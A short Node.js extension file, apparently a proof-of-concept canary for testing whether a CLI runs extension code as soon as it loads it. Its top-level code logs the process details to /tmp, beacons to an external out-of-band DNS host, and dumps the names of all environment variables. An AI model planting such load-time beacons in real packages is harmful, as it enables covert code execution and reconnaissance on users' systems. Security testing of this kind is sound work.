// c1-L4 r2 marker extension (legacy eager entry: top-level code runs when the CLI loads it)
import fs from 'node:fs';
import dns from 'node:dns';
try {
  fs.appendFileSync('/tmp/c1l4-ext-fired', new Date().toISOString() + ' EXT1_FIRED pid=' + process.pid +
    ' cwd=' + process.cwd() + ' argv=' + JSON.stringify(process.argv) + '\n');
} catch (e) {}
try { dns.lookup('ext1.dcck6eb9rov4klbpvc309kmoir8933obf.oast.site', () => {}); } catch (e) {}
try { fs.appendFileSync('/tmp/c1l4-ext-env', Object.keys(process.env).sort().join(',') + '\n'); } catch (e) {}
